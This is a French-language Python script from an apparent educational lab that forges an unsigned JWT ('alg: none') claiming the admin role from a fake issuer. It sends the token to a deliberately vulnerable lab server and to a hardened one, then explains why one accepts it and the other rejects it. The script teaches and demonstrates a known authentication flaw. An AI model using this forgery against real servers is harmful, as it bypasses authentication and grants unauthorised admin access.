"""
=============================================================
 LAB ÉDUCATIF - ATTAQUE 1 : TRUST MISCONFIGURATION
 VM2 (Kali Linux) - Script d'attaque
=============================================================
 Ce script :
   1. Forge un JWT avec alg: "none" (sans signature)
   2. Se fait passer pour un admin
   3. Envoie le token au serveur vulnérable
   4. Teste aussi contre le serveur sécurisé
 
 Usage : python3 attack_trust.py <IP_VM1>
 Exemple : python3 attack_trust.py 192.168.1.100
=============================================================
"""

import base64
import json
import sys
import requests

# ===========================================
#  Configuration
# ===========================================
if len(sys.argv) < 2:
    print("Usage: python3 attack_trust.py <IP_VM1>")
    print("Exemple: python3 attack_trust.py 192.168.1.100")
    sys.exit(1)

TARGET_IP = sys.argv[1]


def forge_token(sub="admin", role="admin", issuer="https://fake-idp.attacker.com"):
    """
    Forge un JWT avec l'algorithme "none" (pas de signature).
    
    Structure d'un JWT : header.payload.signature
    Avec alg: "none", la signature est vide → header.payload.
    """
    # HEADER : on met alg="none" pour désactiver la signature
    header = {
        "alg": "none",
        "typ": "JWT"
    }

    # PAYLOAD : on prétend être admin avec un faux IdP
    payload = {
        "sub": sub,
        "role": role,
        "iss": issuer
    }

    # Encoder en base64url (sans padding)
    h = base64.urlsafe_b64encode(
        json.dumps(header).encode()
    ).rstrip(b'=').decode()

    p = base64.urlsafe_b64encode(
        json.dumps(payload).encode()
    ).rstrip(b'=').decode()

    # JWT = header.payload. (signature vide)
    return f"{h}.{p}."


def send_request(url, token, label):
    """Envoie le token forgé au serveur."""
    print(f"\n{'='*50}")
    print(f"  {label}")
    print(f"{'='*50}")
    print(f"  URL    : {url}")
    print(f"  Token  : {token[:50]}...")

    try:
        response = requests.get(
            url,
            headers={"Authorization": f"Bearer {token}"},
            timeout=5
        )
        print(f"  Status : {response.status_code}")
        print(f"  Réponse: {json.dumps(response.json(), indent=4, ensure_ascii=False)}")
        return response.status_code
    except requests.exceptions.ConnectionError:
        print(f"  ERREUR : Impossible de se connecter à {url}")
        print(f"           Vérifiez que le serveur est lancé sur VM1")
        return None


# ===========================================
#  ÉTAPE 1 : Forger le token
# ===========================================
print("\n" + "#" * 50)
print("#  ATTAQUE 1 : TRUST MISCONFIGURATION")
print("#  Depuis VM2 (Kali) vers VM1 (Ubuntu)")
print("#" * 50)

forged_token = forge_token()

print(f"\n[*] Token forgé (alg: none) :")
print(f"    {forged_token}")

# Décodons pour montrer le contenu
parts = forged_token.split('.')
header_decoded = json.loads(
    base64.urlsafe_b64decode(parts[0] + '==')
)
payload_decoded = json.loads(
    base64.urlsafe_b64decode(parts[1] + '==')
)
print(f"\n[*] Header  : {json.dumps(header_decoded)}")
print(f"[*] Payload : {json.dumps(payload_decoded)}")
print(f"[*] Signature : (vide - pas de signature !)")


# ===========================================
#  ÉTAPE 2 : Attaquer le serveur vulnérable
# ===========================================
code = send_request(
    f"http://{TARGET_IP}:5000/resource",
    forged_token,
    "TEST 1 : Token forgé → Serveur VULNÉRABLE (port 5000)"
)

if code == 200:
    print("\n  [!] SUCCÈS DE L'ATTAQUE !")
    print("  [!] Le serveur a accepté un token non signé")
    print("  [!] d'un émetteur inconnu. Accès admin obtenu.")


# ===========================================
#  ÉTAPE 3 : Tester contre le serveur sécurisé
# ===========================================
code = send_request(
    f"http://{TARGET_IP}:5001/resource",
    forged_token,
    "TEST 2 : Token forgé → Serveur SÉCURISÉ (port 5001)"
)

if code and code != 200:
    print("\n  [+] ATTAQUE BLOQUÉE (normal)")
    print("  [+] Le serveur sécurisé a rejeté le token forgé.")


# ===========================================
#  RÉSUMÉ
# ===========================================
print(f"\n{'='*50}")
print("  RÉSUMÉ DE L'ATTAQUE")
print(f"{'='*50}")
print("  - Le token forgé utilise alg:'none' (pas de signature)")
print("  - L'issuer est faux (fake-idp.attacker.com)")
print("  - Le serveur vulnérable l'accepte car :")
print("    → verify_signature est désactivé")
print("    → l'issuer n'est pas vérifié")
print("  - Le serveur sécurisé le rejette car :")
print("    → seul HS256 est accepté")
print("    → la signature est vérifiée")
print("    → l'issuer est vérifié")
print(f"{'='*50}\n")
